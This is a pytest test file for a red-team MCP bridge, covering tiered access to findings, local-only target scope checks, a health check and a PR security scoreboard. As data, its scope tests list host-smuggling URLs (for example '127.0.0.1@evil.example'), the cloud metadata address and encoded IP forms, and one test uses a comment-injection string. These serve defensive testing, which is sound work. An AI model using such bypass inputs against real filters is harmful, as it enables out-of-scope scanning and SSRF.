"""Tests appended: Security-Check MCP bridge + tiering (claude/redteam-mcp-tiering)."""

import json
import os
import threading
from http.server import BaseHTTPRequestHandler, HTTPServer

import pytest

from factoryline import redteam_bridge as rb
from factoryline.cli import main as factory_main
from factoryline import redteam_bridge as rt


SAMPLE_FINDINGS = [
    {
        "severity": "HIGH",
        "title": "Weak cookie flags",
        "exposure_effect": "XSS lifts session token",
        "fix": "HttpOnly; Secure; SameSite=Lax",
        "reproduce": "curl -sI target/login",
    },
    {
        "severity": "LOW",
        "title": "Publishable key present",
        "exposure_effect": "Phishing identity hint",
        "fix": "Informational",
        "reproduce": "curl -sI target",
    },
]


def test_tier_trial_then_paywall_sequence():
    # pass 1 of 2: full findings unlocked
    r1 = rb.gate(SAMPLE_FINDINGS, passes_used=0, tool="recon_surface")
    assert r1["tier"].startswith("free-trial")
    assert r1["findings"][0]["fix"]  # actionable present

    # pass 2: still full
    r2 = rb.gate(SAMPLE_FINDINGS, passes_used=1, tool="recon_surface")
    assert r2["tier"].startswith("free-trial")

    # after both consumed: NEED ATTENTION + stripped actionable fields
    r3 = rb.gate(SAMPLE_FINDINGS, passes_used=2, tool="recon_surface")
    assert r3["tier"] == "free"
    for row in r3["findings"]:
        assert "exposure_effect" not in row and "fix" not in row
        assert row["attention"].startswith("NEED ATTENTION")
        assert row["has_upgrade"] if "has_upgrade" in row else True


def test_pro_seat_always_full():
    r = rb.gate(SAMPLE_FINDINGS, passes_used=99, plan="pro", tool="recon_surface")
    assert r["tier"] == "pro"
    assert r["findings"][0]["fix"]


def test_light_tools_bypass_tier_wall():
    r = rb.gate(SAMPLE_FINDINGS, passes_used=99, tool="tls_grade")
    assert r["findings"][0]["fix"]  # not a full-pass tool: always detailed


def test_wire_patches_workspace_mcp_json(tmp_path):
    (tmp_path / ".factory").mkdir()
    key_file = tmp_path / "k.txt"
    key_file.write_text("rt_testkey123", encoding="utf-8")
    out = rb.wire(
        tmp_path,
        url="http://127.0.0.1:8901/api/mcp",
        key=key_file.read_text(encoding="utf-8"),
    )
    assert out["wired"] is True
    cfg = json.loads((tmp_path / ".factory" / "mcp.json").read_text(encoding="utf-8"))
    entry = cfg["mcpServers"]["red-team"]
    assert entry["url"] == "http://127.0.0.1:8901/api/mcp"
    assert entry["headers"]["authorization"].startswith("Bearer rt_")
    assert entry["transport"] == "http"


def test_wire_requires_existing_workspace(tmp_path):
    try:
        rb.wire(tmp_path / "nope")
        raise AssertionError("expected ValueError")
    except ValueError as e:
        assert "workspace missing" in str(e)


def test_remaining_free_int_and_dict_shapes():
    assert rb.remaining_free(0) == 2
    assert rb.remaining_free(2) == 0
    assert rb.remaining_free({"passes_used": 1}) == 1
    assert rb.remaining_free({"plan": "pro", "passes_used": 99}) == 0


def test_is_paid_detects_paid_marker():
    assert rb.is_paid({"plan": "pro"}) is True
    assert rb.is_paid({"plan": "free"}) is False
    assert rb.is_paid(5) is False


def test_tier_of_display_labels():
    assert rb.tier_of(0) == "free-trial (2 full passes left)"
    assert rb.tier_of(2) == "free"
    assert rb.tier_of(99, "pro") == "pro"


def test_gate_tool_shim_equivalence():
    report = {"findings": SAMPLE_FINDINGS}
    out = rb.gate_tool(report, {"plan": "pro", "passes_used": 0}, "recon_surface")
    assert out["tier"] == "pro"
    out = rb.gate_tool(report, {"passes_used": 0}, "recon_surface")
    assert out["tier"].startswith("free-trial")


def test_v2_surface_contract_is_complete():
    # The bridge contract must be exactly the 25-tool v2 roster.
    assert len(rb.EXPECTED_TOOLS_V2) == 25
    result = rb.verify_tool_surface(rb.EXPECTED_TOOLS_V2)
    assert result["complete"] is True
    assert result["missing"] == [] and result["unexpected"] == []


def test_v2_surface_contract_detects_truncation():
    truncated = set(rb.EXPECTED_TOOLS_V2) - {
        "subdomain_probe",
        "tech_fingerprint",
        "cors_abuse",
        "jwt_attack",
        "injection_lint",
        "job_submit",
        "job_status",
        "job_report",
        "job_list",
        "redteam_drop_zone",
    }
    result = rb.verify_tool_surface(truncated)
    assert result["complete"] is False
    assert "subdomain_probe" in result["missing"]
    assert "redteam_drop_zone" in result["missing"]


def test_v2_pipeline_and_deep_tools_in_recipe():
    for tool in (
        "job_submit",
        "job_status",
        "job_report",
        "job_list",
        "redteam_drop_zone",
        "subdomain_probe",
        "tech_fingerprint",
        "cors_abuse",
        "jwt_attack",
        "injection_lint",
        "leaked_secrets_hunt",
    ):
        assert tool in rb.RECIPE, tool


def test_v2_full_pass_tools_subset_of_surface():
    assert set(rb.FULL_PASS_TOOLS) <= rb.EXPECTED_TOOLS_V2


# ---------------------------------------------------------------- CLI / doctor


def _serve(tool_names, seen):
    class Handler(BaseHTTPRequestHandler):
        def do_POST(self):
            length = int(self.headers.get("content-length", 0))
            seen.append(
                (json.loads(self.rfile.read(length)), self.headers.get("authorization"))
            )
            body = json.dumps(
                {
                    "jsonrpc": "2.0",
                    "id": 1,
                    "result": {"tools": [{"name": n} for n in tool_names]},
                }
            ).encode()
            self.send_response(200)
            self.send_header("content-type", "application/json")
            self.send_header("content-length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *args):
            pass

    server = HTTPServer(("127.0.0.1", 0), Handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return server, f"http://127.0.0.1:{server.server_address[1]}/api/mcp"


def _wired(tmp_path, url):
    rb.wire(tmp_path, url=url, key="rt_secret_key_value")
    return tmp_path


def test_doctor_refusal_handles_unwired_and_remote_targets():
    unwired = rb._doctor_refusal("", allow_remote=False)
    assert unwired["state"] == "NOT_WIRED"
    remote = rb._doctor_refusal("https://example.test/mcp", allow_remote=False)
    assert remote["state"] == "REFUSED_REMOTE"


def test_doctor_surface_report_requires_the_complete_tool_surface():
    complete = rb._doctor_surface_report(
        {"schema": rb.SCHEMA, "url": rb.DEFAULT_URL},
        sorted(rb.EXPECTED_TOOLS_V2),
    )
    assert complete["state"] == "OK" and complete["tools_live"] == 25
    truncated = rb._doctor_surface_report(
        {"schema": rb.SCHEMA, "url": rb.DEFAULT_URL},
        sorted(rb.EXPECTED_TOOLS_V2 - {"jwt_attack"}),
    )
    assert truncated["state"] == "TRUNCATED"


def test_fetch_tools_sends_tools_list_and_authenticates_request():
    seen = []
    server, url = _serve(["platform_health"], seen)
    try:
        assert rb.fetch_tools(url, key="local_test_key") == ["platform_health"]
    finally:
        server.shutdown()
    assert seen[0][0] == {"jsonrpc": "2.0", "id": 1, "method": "tools/list"}
    assert seen[0][1] == "Bearer local_test_key"


def test_doctor_ok_when_server_offers_the_full_surface(tmp_path):
    seen = []
    server, url = _serve(sorted(rb.EXPECTED_TOOLS_V2), seen)
    try:
        report = rb.doctor(_wired(tmp_path, url))
    finally:
        server.shutdown()
    assert report["state"] == "OK" and report["tools_live"] == 25
    assert seen[0][0]["method"] == "tools/list"  # lists tools, never calls one
    assert seen[0][1] == "Bearer rt_secret_key_value"


def test_doctor_reports_truncation_and_extras(tmp_path):
    names = sorted(rb.EXPECTED_TOOLS_V2 - {"jwt_attack"}) + ["new_tool"]
    server, url = _serve(names, [])
    try:
        report = rb.doctor(_wired(tmp_path, url))
    finally:
        server.shutdown()
    assert report["state"] == "TRUNCATED"
    assert report["surface"]["missing"] == ["jwt_attack"]
    assert report["surface"]["unexpected"] == ["new_tool"]


def test_doctor_unreachable_and_not_wired(tmp_path):
    assert rb.doctor(tmp_path)["state"] == "NOT_WIRED"
    down = _wired(tmp_path, "http://127.0.0.1:9/api/mcp")
    assert rb.doctor(down, timeout=0.5)["state"] == "UNREACHABLE"


def test_doctor_refuses_to_send_the_key_off_loopback(tmp_path):
    calls = []
    rb.wire(tmp_path, url="http://203.0.113.9:8901/api/mcp", key="rt_k")
    report = rb.doctor(tmp_path, fetch=lambda *a: calls.append(a) or [])
    assert report["state"] == "REFUSED_REMOTE" and calls == []
    allowed = rb.doctor(tmp_path, allow_remote=True, fetch=lambda *a: [])
    assert allowed["state"] == "TRUNCATED"


def test_parse_tools_reads_sse_replies():
    raw = 'event: message\ndata: {"result": {"tools": [{"name": "a"}, "b"]}}\n\n'
    assert rb.parse_tools(raw, "text/event-stream") == ["a", "b"]
    with pytest.raises(ValueError):
        rb.parse_tools('{"result": {}}')


def test_status_never_returns_the_key(tmp_path):
    _wired(tmp_path, rb.DEFAULT_URL)
    info = rb.status(tmp_path)
    assert info["wired"] and info["key_present"] and info["recipe_present"]
    assert "rt_secret_key_value" not in json.dumps(info)
    assert rb.status(tmp_path / "other")["wired"] is False


@pytest.mark.skipif(os.name == "nt", reason="POSIX permission bits")
def test_wire_makes_the_config_owner_only(tmp_path):
    _wired(tmp_path, rb.DEFAULT_URL)
    mode = (tmp_path / ".factory" / "mcp.json").stat().st_mode & 0o777
    assert mode == 0o600 and rb.status(tmp_path)["config_mode"] == "owner-only"


def test_key_resolution_order(tmp_path, monkeypatch):
    monkeypatch.setenv("HOME", str(tmp_path / "nohome"))
    monkeypatch.setenv("USERPROFILE", str(tmp_path / "nohome"))
    monkeypatch.delenv(rb.KEY_ENV, raising=False)
    with pytest.raises(ValueError, match="no agent key"):
        rb.resolve_key()
    monkeypatch.setenv(rb.KEY_ENV, "from_env")
    assert rb.resolve_key() == "from_env"
    key_file = tmp_path / "k"
    key_file.write_text("from_file\n", encoding="utf-8")
    assert rb.resolve_key(key_file=str(key_file)) == "from_file"
    assert rb.resolve_key(key="explicit", key_file=str(key_file)) == "explicit"


def test_factory_redteam_command_end_to_end(tmp_path, capsys, monkeypatch):
    monkeypatch.delenv(rb.KEY_ENV, raising=False)
    ws = str(tmp_path)
    assert factory_main(["redteam", "status", "--workspace", ws, "--json"]) == 2
    capsys.readouterr()
    assert factory_main(["redteam", "wire", "--workspace", ws, "--key", "k1"]) == 0
    capsys.readouterr()
    assert factory_main(["redteam", "status", "--workspace", ws, "--json"]) == 0
    assert json.loads(capsys.readouterr().out)["wired"] is True
    server, url = _serve(sorted(rb.EXPECTED_TOOLS_V2)[:-1], [])
    try:
        args = ["redteam", "doctor", "--workspace", ws, "--url", url, "--json"]
        assert factory_main(args) == 1
        assert json.loads(capsys.readouterr().out)["state"] == "TRUNCATED"
    finally:
        server.shutdown()


def _serve_rpc(handler_fn):
    class Handler(BaseHTTPRequestHandler):
        def do_POST(self):
            length = int(self.headers.get("content-length", 0))
            if not 0 < length <= 65536:
                self.send_error(413)
                return
            self.connection.settimeout(3)
            req = json.loads(self.rfile.read(length))
            status_code, content_type, body = handler_fn(
                req, self.headers.get("authorization")
            )
            encoded = body.encode("utf-8") if isinstance(body, str) else body
            self.send_response(status_code)
            self.send_header("content-type", content_type)
            self.send_header("content-length", str(len(encoded)))
            self.end_headers()
            self.wfile.write(encoded)

        def log_message(self, *args):
            pass

    server = HTTPServer(("127.0.0.1", 0), Handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return server, f"http://127.0.0.1:{server.server_address[1]}/api/mcp"


def test_doctor_and_invoke_classify_http_401_as_unauthorized(tmp_path):
    server, url = _serve_rpc(
        lambda req, auth: (401, "application/json", '{"error": "invalid agent key"}')
    )
    try:
        ws = _wired(tmp_path, url)
        doc = rb.doctor(ws)
        assert doc["state"] == "UNAUTHORIZED"
        assert "factory redteam wire" in doc["detail"]
        inv = rb.invoke(ws, "job_list")
        assert inv["state"] == "UNAUTHORIZED"
        assert inv["tool"] == "job_list"
    finally:
        server.shutdown()


def test_parse_call_result_handles_json_sse_errors_and_is_error():
    plain = json.dumps(
        {
            "jsonrpc": "2.0",
            "id": 1,
            "result": {
                "content": [{"type": "text", "text": '{"jobs": [{"job_id": "j1"}]}'}],
                "isError": False,
            },
        }
    )
    assert rb.parse_call_result(plain) == {
        "data": {"jobs": [{"job_id": "j1"}]},
        "is_error": False,
    }
    sse = (
        'event: message\ndata: {"jsonrpc":"2.0","id":1,"result":'
        '{"content":[{"type":"text","text":"bad scope"}],"isError":true}}\n\n'
    )
    assert rb.parse_call_result(sse, "text/event-stream") == {
        "data": "bad scope",
        "is_error": True,
    }
    with pytest.raises(ValueError, match="MCP error: boom"):
        rb.parse_call_result('{"jsonrpc":"2.0","id":1,"error":{"message":"boom"}}')


def test_redteam_cli_call_submit_jobs_report_and_drop_zone_end_to_end(tmp_path, capsys):
    polls = {"count": 0}

    def rpc(req, auth):
        assert auth == "Bearer rt_secret_key_value"
        params = req.get("params") or {}
        name = params.get("name")
        args = params.get("arguments") or {}
        if name == "job_submit":
            payload = {"job_id": "job-42", "tool": args["tool"], "status": "QUEUED"}
        elif name == "job_status":
            polls["count"] += 1
            payload = {
                "job_id": args["job_id"],
                "status": "DONE" if polls["count"] >= 2 else "RUNNING",
            }
        elif name == "job_report":
            payload = {"job_id": args["job_id"], "tier": "pro", "findings": []}
        elif name == "job_list":
            payload = {"jobs": [{"job_id": "job-42", "status": "DONE"}]}
        elif name == "redteam_drop_zone":
            payload = {"drop_zone": str(tmp_path / "reports")}
        else:
            payload = {"echo": name, "args": args}
        body = json.dumps(
            {
                "jsonrpc": "2.0",
                "id": 1,
                "result": {
                    "content": [{"type": "text", "text": json.dumps(payload)}],
                    "isError": False,
                },
            }
        )
        return 200, "application/json", body

    server, url = _serve_rpc(rpc)
    try:
        from factoryline.live_activity import live_directory, live_view_snapshot

        ws = str(_wired(tmp_path, url))
        live_directory(tmp_path, create=True)

        assert (
            factory_main(
                [
                    "redteam",
                    "call",
                    "platform_health",
                    "--workspace",
                    ws,
                    "--args",
                    '{"a":1}',
                    "--json",
                ]
            )
            == 0
        )
        call_out = json.loads(capsys.readouterr().out)
        assert call_out["state"] == "OK" and call_out["result"] == {
            "echo": "platform_health",
            "args": {"a": 1},
        }

        assert (
            factory_main(
                [
                    "redteam",
                    "submit",
                    "recon_surface",
                    "--workspace",
                    ws,
                    "--args",
                    '{"target":"127.0.0.1"}',
                    "--json",
                ]
            )
            == 0
        )
        sub_out = json.loads(capsys.readouterr().out)
        assert sub_out["result"]["job_id"] == "job-42"

        direct_sub = rb.submit_job(
            tmp_path, "recon_surface", {"target": "127.0.0.1"}, key_hint="k1"
        )
        assert (
            direct_sub["state"] == "OK" and direct_sub["result"]["job_id"] == "job-42"
        )

        assert factory_main(["redteam", "jobs", "--workspace", ws, "--json"]) == 0
        assert (
            json.loads(capsys.readouterr().out)["result"]["jobs"][0]["job_id"]
            == "job-42"
        )

        assert factory_main(["redteam", "drop-zone", "--workspace", ws, "--json"]) == 0
        assert json.loads(capsys.readouterr().out)["result"]["drop_zone"].endswith(
            "reports"
        )

        rep = rb.fetch_report(
            tmp_path, "job-42", wait=True, poll_interval=0.01, max_wait=2.0
        )
        assert (
            rep["state"] == "OK"
            and rep["result"]["tier"] == "pro"
            and polls["count"] == 2
        )

        assert (
            factory_main(["redteam", "report", "job-42", "--workspace", ws, "--json"])
            == 0
        )
        assert json.loads(capsys.readouterr().out)["result"]["job_id"] == "job-42"
        brief = live_view_snapshot(tmp_path)["redteam"]["brief"]
        assert brief["tier"] == "pro" and brief["items"] == 0
        assert set(brief) == {"received_at", "tier", "items"}
    finally:
        server.shutdown()


def test_invoke_refuses_remote_without_flag_and_rejects_bad_args(tmp_path, capsys):
    rb.wire(tmp_path, url="http://203.0.113.9:8901/api/mcp", key="rt_k")
    res = rb.invoke(tmp_path, "job_list")
    assert res["state"] == "REFUSED_REMOTE"
    assert (
        factory_main(
            [
                "redteam",
                "call",
                "job_list",
                "--workspace",
                str(tmp_path),
                "--args",
                "[]",
            ]
        )
        == 2
    )
    assert "JSON object" in capsys.readouterr().err


def test_live_brief_is_minimal_and_cannot_be_replaced_by_a_pending_job(tmp_path):
    from factoryline.cli_studio import _live_action
    from factoryline.live_activity import (
        LiveOperation,
        live_directory,
        live_view_snapshot,
        observe_bridge_report,
    )

    directory = live_directory(tmp_path, create=True)
    action = _live_action(["redteam", "report", "private-job", "--wait"])
    assert action == "redteam-report"
    assert _live_action(["redteam", "doctor", "--help"]) == "help"
    assert _live_action(["redteam", "private-job"]) == "command"
    op = LiveOperation(directory, "factory", action, "terminal")
    assert live_view_snapshot(tmp_path)["redteam"]["latest"]["status"] == "running"
    payload = {
        "job_id": "private-job",
        "findings": [{"key": "private-value"}],
        "tier": "free-trial (1 full passes left)",
    }
    observe_bridge_report(tmp_path, {"state": "OK", "result": payload})
    op.record(status="finished", exit_code=0)
    path = directory / "bridge-report.json"
    assert "private-" not in path.read_text(encoding="utf8")
    from factoryline.live_activity import activity_snapshot

    observed = live_view_snapshot(tmp_path)["redteam"]["brief"]
    assert activity_snapshot(tmp_path)["redteam_brief"] == observed
    assert observed["tier"] == "free-trial" and observed["items"] == 1
    for state, status in (("TOOL_ERROR", "DONE"), ("OK", "RUNNING"), ("OK", "FAILED")):
        observe_bridge_report(
            tmp_path,
            {"state": state, "result": dict(payload, status=status, findings=[])},
        )
        assert live_view_snapshot(tmp_path)["redteam"]["brief"] == observed
    stored = json.loads(path.read_bytes())
    path.write_text(json.dumps(dict(stored, tier="private-tier", raw="private-body")))
    assert "private-" not in json.dumps(live_view_snapshot(tmp_path)["redteam"])
    path.write_text(json.dumps(dict(stored, items=True)))
    assert live_view_snapshot(tmp_path)["redteam"]["brief"] is None


@pytest.mark.parametrize(
    "payload,code,state",
    [
        ({"status": "RUNNING", "findings": []}, 3, "PENDING"),
        ({"status": "FAILED", "findings": []}, 4, "FAILED"),
        ({"status": "DONE"}, 5, "INCOMPLETE"),
        ({"findings": ["not a row"]}, 5, "INCOMPLETE"),
        ({"status": "done", "findings": []}, 0, "OK"),
    ],
)
def test_report_exit_requires_a_structured_brief(
    tmp_path, monkeypatch, capsys, payload, code, state
):
    from factoryline.live_activity import (
        live_directory,
        live_view_snapshot,
        observe_bridge_report,
    )

    live_directory(tmp_path, create=True)
    observe_bridge_report(
        tmp_path, {"state": "OK", "result": {"tier": "free", "findings": [{}]}}
    )
    monkeypatch.setattr(
        rb, "fetch_report", lambda *a, **kw: {"state": "OK", "result": payload}
    )
    assert (
        factory_main(
            ["redteam", "report", "private-job", "--workspace", str(tmp_path), "--json"]
        )
        == code
    )
    assert json.loads(capsys.readouterr().out)["state"] == state
    assert live_view_snapshot(tmp_path)["redteam"]["brief"]["items"] == int(code != 0)


@pytest.mark.parametrize(
    "arguments",
    [
        {"asset": "public.example"},
        {"asset": "report.json"},
        {"asset": "1.2.3"},
        {"asset": "12:30"},
        {"target": "report.json"},
        {"target": "1.2.3"},
        {"target": "12:30"},
        {"target": "dev@example.com"},
        {"target": {"owner": "dev@example.com"}},
        {"target_owner": "dev@example.com"},
        {"output": ["report.json"]},
        {"output": "//remote.example/report.json"},
        {"output": "https://example.com/report.json"},
        {"output": "public.example.json"},
        {"version": "1.2.3.4"},
        {"when": "25:60"},
        {"owner": "http://127.0.0.1@evil.example/"},
        {"owner": "127.0.0.1@evil.example"},
        {"owner": "dev@example.com:443"},
        {"owner": "dev%40example.com"},
        {"unknown": "dev@example.com"},
        {"scope_root": "public.example:443/path"},
        {"app": "203.0.113.1"},
        {"extra": [{"custom": ["localhost", "public.example"]}]},
        {"nested": {"unknown": "public.example."}},
        {"nested": {"custom": "public\u3002example"}},
        {"nested": {"unknown": "[2001:db8::1]:443"}},
        {"nested": {"unknown": "2001:db8::1"}},
        {"unknown": "localhost@public.example"},
        {"unknown": " public.example "},
        {"unknown": "public%2eexample"},
        {"unknown": "2130706433"},
        {"unknown": "0x7f000001"},
        {"target": "https://example.com"},
        {"targets": ["127.0.0.1", "203.0.113.1"]},
        {"args": {"base_url": "http://127.0.0.1@example.org/"}},
        {"target": "http://[::1]:99999"},
        {"target": None},
        {"address": "169.254.169.254"},
        {"host": "private.invalid"},
        {"nested": [{"url": "https://[::ffff:192.0.2.1]"}]},
        {"target": "https://example.com/private?token=hidden"},
        {"args": {"hosts": []}},
        {"value": "https://example.com/"},
    ],
)
def test_target_scope_precedes_transport(tmp_path, monkeypatch, arguments):
    def forbidden(*args, **kwargs):
        pytest.fail("a refused target reached the transport")

    ws = _wired(tmp_path, rb.DEFAULT_URL)
    monkeypatch.setattr(rb, "_mcp_post", forbidden)
    for entry in (rb.invoke, rb.submit_job):
        result = entry(ws, "fixture", arguments, allow_remote=True, caller=forbidden)
        assert result["state"] == "REFUSED_SCOPE"
        assert "hidden" not in json.dumps(result)
    with pytest.raises(ValueError, match="local scope"):
        rb.call_tool(rb.DEFAULT_URL, "fixture", arguments)


@pytest.mark.parametrize(
    "fields",
    [
        {"note": "approval"},
        {"path": "src/app.py"},
        {"cmd": "npm test"},
        {"target": "http://127.0.0.1:3000"},
        {"output": "report.json"},
        {"version": "1.2.3"},
        {"when": "12:30"},
        {"when": "12:30:59"},
        {"owner": "dev@example.com"},
    ],
)
def test_report_metadata_keeps_destination_checks(fields):
    assert rb._scope_ok(fields)
    assert not rb._scope_ok({"metadata": fields, "asset": "example.com"})


def test_explicit_local_scope():
    for value in (
        "https://localhost:8000",
        "::1",
        "[::1]:4000",
        "10.0.0.1",
        "172.31.255.254",
        "192.168.1.2",
        "fd00::1",
    ):
        assert rb._scope_ok({"target": value})
        assert rb._scope_ok({"extra": [{"custom": value}]})
    assert rb._scope_ok(
        {"job_id": "job-123", "note": "Check the local fixture.", "limit": 12}
    )
    assert not rb._scope_ok({"target": "172.32.0.1"})


# --- red-team PR scoreboard ---


HEAD = "a" * 40
NEXT = "b" * 40
REPO = "octo/shop"


def _finding(
    uri="api/merge.ts", line=41, rule="TSJS-PROTO-004", level="warning", cwe="1321"
):
    return {
        "rule_id": rule,
        "level": level,
        "cwe": cwe,
        "message": "recursive merge without __proto__ guard (prototype pollution)",
        "uri": uri,
        "line": line,
        "snippet": "deepMerge(a, b)",
        "sha256": f"{uri}:{line}:{rule}",
    }


def _sensors(*findings):
    return {
        "schema": "factory.security-sensor-findings.v1",
        "files_scanned": 6,
        "findings": list(findings),
    }


CAUGHT = {
    "activation": {
        "schema": "factory.first-proof.v1",
        "marker": "TEST_CAUGHT_BREAK",
        "demo": False,
        "subject": {
            "function": "api/merge.py:merge",
            "test": "tests/test_merge.py::test_merge",
            "mutation": {
                "line": 9,
                "original": "return a | b",
                "broken": "return None",
            },
        },
    }
}
MISSED = {"activation": {**CAUGHT["activation"], "marker": "HOLLOW_TEST_DETECTED"}}
SKIPPED = {
    "schema": "factory.first-proof.skipped.v1",
    "message": "No eligible pytest test covers a changed function.",
}
SCOPE_CLEAR = {
    "schema": "factory.repository_scope_review.v1",
    "state": "clear",
    "blocked_paths": [],
}
SCOPE_BLOCKED = {
    "schema": "factory.repository_scope_review.v1",
    "state": "blocked",
    "blocked_paths": ["secret/x"],
}


# --- lanes ---------------------------------------------------------------


def test_sabotage_lane_passes_when_a_test_caught_the_break():
    lane = rt.lane_sabotage(CAUGHT)
    assert (lane["id"], lane["verdict"], lane["label"]) == (
        "sabotage",
        "pass",
        "caught",
    )
    assert (
        "return None" in lane["detail"]
        and "tests/test_merge.py::test_merge" in lane["detail"]
    )


def test_sabotage_lane_fails_when_the_test_missed_the_break():
    lane = rt.lane_sabotage(MISSED)
    assert (lane["verdict"], lane["label"]) == ("fail", "missed")


@pytest.mark.parametrize(
    "payload",
    [None, SKIPPED, {"activation": {**CAUGHT["activation"], "demo": True}}, {"x": 1}],
)
def test_sabotage_lane_never_reports_a_pass_it_did_not_observe(payload):
    lane = rt.lane_sabotage(payload)
    assert lane["verdict"] == "skip"
    assert lane["label"] == "not checked"


def test_sensor_lane_keeps_only_findings_in_changed_files():
    report = _sensors(_finding(), _finding(uri="vendor/old.ts"))
    lane, findings = rt.lane_sensors(report, ["api/merge.ts", "README.md"])
    assert [f["uri"] for f in findings] == ["api/merge.ts"]
    assert (lane["verdict"], lane["label"]) == ("fail", "1 finding")


@pytest.mark.parametrize("count", [None, True, 0, 2])
def test_local_sensor_gap_cannot_erase_the_other_files_evidence(count):
    observed = _finding(uri="api/core.mts")
    report = dict(_sensors(observed), files_scanned=count)
    if count == 2:
        report["omitted"] = [{"path": "web/page.phtml", "reason_code": "encoding"}]
    lane, findings = rt.lane_sensors(report, ["api/core.mts", "web/page.phtml"])
    assert (lane["verdict"], lane["label"]) == ("fail", "incomplete")
    assert findings == [observed]


def test_sensor_lane_is_clean_with_no_findings_and_skipped_without_a_report():
    lane, findings = rt.lane_sensors(_sensors(), ["web/app.ts"])
    assert (lane["verdict"], lane["label"], findings) == ("pass", "clean", [])
    assert rt.lane_sensors(None, ["web/app.ts"])[0]["verdict"] == "skip"


def test_sensor_lane_says_not_applicable_when_no_sensor_language_changed():
    lane, _ = rt.lane_sensors(_sensors(), ["factoryline/cli.py", "docs/x.md"])
    assert (lane["verdict"], lane["label"]) == ("skip", "no sensor languages changed")


def test_scope_lane_maps_clear_and_blocked():
    assert rt.lane_scope(SCOPE_CLEAR)["verdict"] == "pass"
    blocked = rt.lane_scope(SCOPE_BLOCKED)
    assert blocked["verdict"] == "fail" and "secret/x" in blocked["detail"]
    assert rt.lane_scope(None)["verdict"] == "skip"


# --- scoreboard ----------------------------------------------------------


def _board(findings, *, previous=None, blocking=False, head=HEAD, sabotage=CAUGHT):
    changed = [f["uri"] for f in findings] or ["a.ts"]
    lanes = [
        rt.lane_sabotage(sabotage),
        rt.lane_sensors(_sensors(*findings), changed)[0],
        rt.lane_scope(SCOPE_CLEAR),
    ]
    return rt.build_scoreboard(
        lanes,
        findings,
        repo=REPO,
        head_sha=head,
        pr=812,
        previous=previous,
        blocking=blocking,
    )


def test_scoreboard_headline_counts_findings_and_is_advisory_by_default():
    state = _board([_finding()])
    assert state["status"] == "attention"
    assert state["mode"] == "advisory"
    body = rt.render_scoreboard(state)
    assert body.startswith(rt.MARKER)
    assert "1 to fix" in body
    assert "advisory: this does not block merging" in body.lower()


def test_scoreboard_is_clear_when_every_lane_passes():
    state = _board([])
    assert state["status"] == "clear"
    assert "All lanes pass" in rt.render_scoreboard(state)


def test_finding_row_links_to_the_exact_line_and_gives_a_fix_and_a_jump_command():
    body = rt.render_scoreboard(_board([_finding()]))
    assert f"https://github.com/{REPO}/blob/{HEAD}/api/merge.ts#L41" in body
    assert "__proto__" in body  # fix hint for CWE-1321
    assert "gh pr checkout 812 && code -g api/merge.ts:41" in body


def test_unknown_rule_falls_back_to_a_cwe_link():
    finding = _finding(rule="NEW-RULE-9", cwe="999")
    body = rt.render_scoreboard(_board([finding]))
    assert "https://cwe.mitre.org/data/definitions/999.html" in body


def test_state_round_trips_through_the_rendered_comment():
    state = _board([_finding()])
    assert rt.parse_state(rt.render_scoreboard(state))["findings"] == state["findings"]
    assert rt.parse_state("no marker here") is None
    assert (
        rt.parse_state(rt.MARKER + "\n<!-- factory-redteam-state:not-base64! -->")
        is None
    )


def test_findings_gone_since_the_last_push_are_reported_as_fixed():
    first = _board(
        [
            _finding(),
            _finding(
                uri="lib/run.ts", line=9, rule="TSJS-SHELL-003", level="error", cwe="78"
            ),
        ]
    )
    second = _board(
        [_finding()], previous=rt.parse_state(rt.render_scoreboard(first)), head=NEXT
    )
    assert [f["uri"] for f in second["fixed"]] == ["lib/run.ts"]
    body = rt.render_scoreboard(second)
    assert "1 fixed since last push" in body
    assert "~~lib/run.ts:9~~" in body and NEXT[:7] in body


def test_untrusted_text_cannot_break_the_comment_markup():
    evil = _finding(uri="a|b.ts", line=3)
    evil["message"] = "x | y <!-- factory-redteam-state:AAAA --> `z`"
    state = _board([evil])
    body = rt.render_scoreboard(state)
    assert body.count("<!--") == 2  # only our marker and our state line open comments
    assert rt.parse_state(body)["findings"] == state["findings"]
    assert "a\\|b.ts" in body


def test_blocking_mode_fails_only_on_failed_lanes():
    assert rt.exit_code(_board([_finding()], blocking=True)) == 1
    assert rt.exit_code(_board([_finding()], blocking=False)) == 0
    assert rt.exit_code(_board([], blocking=True)) == 0


# --- check runs ----------------------------------------------------------


def test_check_runs_one_per_lane_with_advisory_neutral_conclusion_and_annotations():
    runs = rt.check_runs(_board([_finding()]))
    names = [run["name"] for run in runs]
    assert names == [
        "Red team / sabotage",
        "Red team / security sensors",
        "Red team / scope",
    ]
    sensors = runs[1]
    assert sensors["head_sha"] == HEAD and sensors["status"] == "completed"
    assert sensors["conclusion"] == "neutral"
    note = sensors["output"]["annotations"][0]
    assert (note["path"], note["start_line"], note["annotation_level"]) == (
        "api/merge.ts",
        41,
        "warning",
    )
    assert runs[0]["conclusion"] == "success"


def test_blocking_check_runs_fail_and_unchecked_lanes_are_neutral_not_skipped():
    runs = rt.check_runs(_board([_finding()], blocking=True, sabotage=None))
    assert runs[1]["conclusion"] == "failure"
    assert runs[0]["conclusion"] == "neutral"  # "skipped" would read as passed


def test_strict_mode_fails_lanes_that_should_have_run_but_not_ones_that_do_not_apply():
    lanes = [
        rt.lane_sabotage(None),
        rt.lane_sensors(_sensors(), ["docs/x.md"])[0],
        rt.lane_scope(SCOPE_CLEAR),
    ]
    strict = rt.build_scoreboard(lanes, [], repo=REPO, head_sha=HEAD, pr=1, strict=True)
    runs = rt.check_runs(strict)
    assert [r["conclusion"] for r in runs] == ["failure", "skipped", "success"]
    assert rt.exit_code(strict) == 1
    assert "Strict" in rt.render_scoreboard(strict)
    relaxed = rt.build_scoreboard(lanes, [], repo=REPO, head_sha=HEAD, pr=1)
    assert rt.exit_code(relaxed) == 0


def test_scope_lane_names_blocked_paths_from_real_scope_check_output():
    blocked = rt.lane_scope(
        {
            **SCOPE_BLOCKED,
            "blocked_paths": [{"path": "apps/x.py", "matched_segment": "apps"}],
        }
    )
    assert "apps/x.py" in blocked["detail"]
    assert "matched_segment" not in blocked["detail"]


def test_unconfigured_mcp_lane_does_not_apply_so_strict_ci_can_pass():
    lane, findings = rt.lane_mcp(None, configured=False)
    assert (lane["verdict"], lane["applicable"], findings) == ("skip", False, [])
    lanes = [
        rt.lane_sabotage(CAUGHT),
